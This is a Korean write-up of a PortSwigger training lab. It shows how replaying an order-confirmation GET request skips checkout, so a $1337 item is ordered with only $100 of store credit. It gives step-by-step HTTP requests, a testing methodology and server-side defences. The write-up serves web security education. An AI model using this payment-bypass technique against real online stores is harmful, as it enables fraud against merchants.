# Lab: Insufficient workflow validation

## 개요

- **난이도**: Practitioner
- **주제**: Business Logic — 워크플로우 검증 부족 / 주문 확인 엔드포인트 재사용 / 결제 우회
- **링크**: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-insufficient-workflow-validation

## 목표

구매 워크플로우의 검증 결함을 이용해 **결제 금액이 차감되지 않은 상태로
"Lightweight l33t leather jacket" 주문을 완료**한다.

- 계정: `wiener:peter`
- 보유 store credit: `$100.00`
- 재킷 정가: `$1337.00` → 정상적으로는 구매 불가

## 배경 개념 — 워크플로우 검증 부족

```
[구매 워크플로우]
  장바구니 담기 → 주문/결제 요청(POST /cart/checkout)
    → 주문 확인 페이지(GET /cart/order-confirmation?order-confirmed=true)

[서버가 가정한 것]
  "주문 확인 페이지는 정상 결제 직후에만 호출된다."
  "order-confirmed=true 이면 결제가 성공한 주문이다."

[실제 결함]
  주문 확인 엔드포인트를 직접 재호출해도,
  현재 장바구니를 기준으로 주문을 완료해 버린다.
  → 결제 요청을 거치지 않아도 주문이 생성되고,
    크레딧 차감/잔액 검증 없이 재킷 주문이 완료된다.

[핵심]
  workflow 의 "순서"와 "상태"를 서버가 강제하지 않고,
  URL/파라미터(order-confirmed=true)를 신뢰한 것이 문제다.
```

## 취약 지점

```
[근본 원인]
  1) 주문 확인 엔드포인트가 선행 결제 상태를 검증하지 않는다.
  2) order-confirmed=true 같은 클라이언트 전달 값을 신뢰한다.
  3) 주문 확정 시점에 장바구니 총액/크레딧을 다시 검증하지 않는다.
  4) 동일 확인 요청을 반복(재전송)해도 새로운 주문으로 처리된다.
  5) 결제 트랜잭션과 주문 확정이 하나의 원자적 단계로 묶여 있지 않다.
```

## 공격 단계

### 1단계 — 정상 주문 흐름 관찰

`wiener:peter` 로 로그인하고, 보유 크레딧으로 살 수 있는 저렴한 상품을 결제한다.

```http
POST /cart/checkout HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>
```

```
[응답]
  HTTP/1.1 303 See Other
  Location: /cart/order-confirmation?order-confirmed=true
```

브라우저는 이 Location 으로 이동해 주문 확인 페이지를 렌더링한다.

```
GET /cart/order-confirmation?order-confirmed=true HTTP/1.1
Host: <lab-host>
```

```
[확인]
  "Your order is on its way!" + 주문 상품/금액 표시
  → 주문 확인 엔드포인트가 실제 주문 확정 역할을 한다.
```

### 2단계 — 확인 요청 확보

1단계에서 사용한 **주문 확인 GET 요청**을 그대로 확보한다.

```
GET /cart/order-confirmation?order-confirmed=true HTTP/1.1
Host: <lab-host>
Cookie: session=<session>
```

```
[의미]
  이 요청은 "결제 완료 후 확인 페이지"처럼 보이지만,
  서버는 이 요청 자체를 주문 확정 트리거로 사용한다.
```

### 3단계 — 재킷을 장바구니에 추가

결제 없이 재킷만 장바구니에 담는다.

```http
POST /cart HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

productId=1&redir=CART&quantity=1
```

```
[상태]
  장바구니 총액 = $1337.00 > 보유 크레딧 $100.00
  → 정상적인 POST /cart/checkout 이라면 거부되어야 한다.
```

### 4단계 — 주문 확인 요청 재전송

2단계에서 확보한 `GET /cart/order-confirmation?order-confirmed=true` 를
**다시 전송**한다. `POST /cart/checkout` 은 보내지 않는다.

```http
GET /cart/order-confirmation?order-confirmed=true HTTP/1.1
Host: <lab-host>
Cookie: session=<session>
```

```
[결과]
  "Your order is on its way!" + 재킷 주문 표시
  크레딧은 차감되지 않음 (잔액 부족 검증 없음)
  → 랩 Solved
```

```
[정리]
  저렴한 상품 정상 결제 → 확인 GET 요청 확보
    → 재킷만 장바구니에 추가
    → checkout 없이 확인 GET 재전송
    → 재킷 주문 완료 + 크레딧 미차감 → 랩 해결
```

## 워크플로우 검증 테스트 방법론

```
[1] 단계(step) 식별
  - 장바구니 → 결제 → 주문 확인 → 배송/완료
  - 각 단계의 요청과 상태 전이를 기록한다.

[2] 단계 건너뛰기 / 재사용
  - 결제 요청 없이 확인/완료 엔드포인트를 직접 호출.
  - 이전 단계에서 확보한 확인 요청을 재전송.
  - 다른 주문의 토큰/파라미터를 재사용.

[3] 서버 상태 검증 여부 확인
  - 선행 결제가 실제로 완료됐는지 서버가 확인하는가.
  - 장바구니 총액/크레딧/재고를 확정 시점에 다시 검증하는가.
  - order-confirmed=true 같은 값이 권한/상태 판단에 쓰이는가.

[4] 반복/동시성
  - 동일 확인 요청을 여러 번 보내 중복 주문이 생성되는지.
  - 결제와 확정 사이에 상태를 바꿔 끼워 넣을 수 있는지.

[5] 결과 검증
  - 주문 내역·크레딧 잔액·재고가 일관되게 변경됐는지 확인.
```

## 방어

```
[근본 원칙]
  워크플로우의 순서와 상태는 서버가 강제한다.
  확인/완료 엔드포인트는 "선행 결제가 성공한 주문"에 대해서만 동작해야 한다.

[구체적 방어]
  1. 서버 측 상태 머신
     - 장바구니 → 결제 대기 → 결제 완료 → 주문 확정 상태를 서버에 저장.
     - 허용된 상태 전이만 수행하고, 순서를 건너뛰면 거부.

  2. 주문 확정 시 재검증
     - 확정 직전에 장바구니 총액, 재고, 크레딧 잔액을 다시 계산.
     - 결제 트랜잭션 성공 여부와 주문을 원자적으로 연결.

  3. 일회용 주문 토큰
     - 결제 시 서버가 일회성 order token 을 발급.
     - 확인 엔드포인트는 해당 토큰이 유효하고 미사용일 때만 처리.
     - 같은 확인 요청의 재전송(중복 주문)을 차단.

  4. 클라이언트 값 불신
     - order-confirmed=true 같은 URL 파라미터를 상태 판단에 사용하지 않는다.
     - 상태는 서버 세션/DB에서만 결정.

  5. 멱등성과 모니터링
     - 주문 확정을 멱등하게 처리하고 중복 결제/주문을 방지.
     - 비정상 워크플로우 호출(결제 없는 확인)에 대한 로깅/알림.
```

## 핵심 정리

- 주문 확인 엔드포인트(`/cart/order-confirmation?order-confirmed=true`)를 **결제 없이 재호출**해 재킷 주문을 완료할 수 있었다.
- 서버가 워크플로우 순서와 결제 상태를 검증하지 않고, 확인 요청 자체를 주문 확정으로 처리한 것이 원인이다.
- 크레딧 차감·잔액 검증이 확정 시점에 다시 수행되지 않아 `$1337` 재킷이 결제 없이 주문됐다.
- 방어는 **서버 측 상태 머신 + 주문 확정 시 재검증 + 일회용 주문 토큰 + 클라이언트 값 불신**이다.

## 배운 점

- "이 페이지는 정상 흐름에서만 호출될 것"이라는 가정은 보안 검증이 아니다.
- 결제/주문 확정처럼 민감한 상태 변경은 반드시 서버가 선행 조건을 확인해야 한다.
- 확인 URL의 쿼리 파라미터(`order-confirmed=true`)는 권한이나 결제 성공의 증거가 될 수 없다.
- 이전 단계에서 확보한 요청을 재사용하는 것만으로 워크플로우를 우회할 수 있다는 점이 핵심이다.
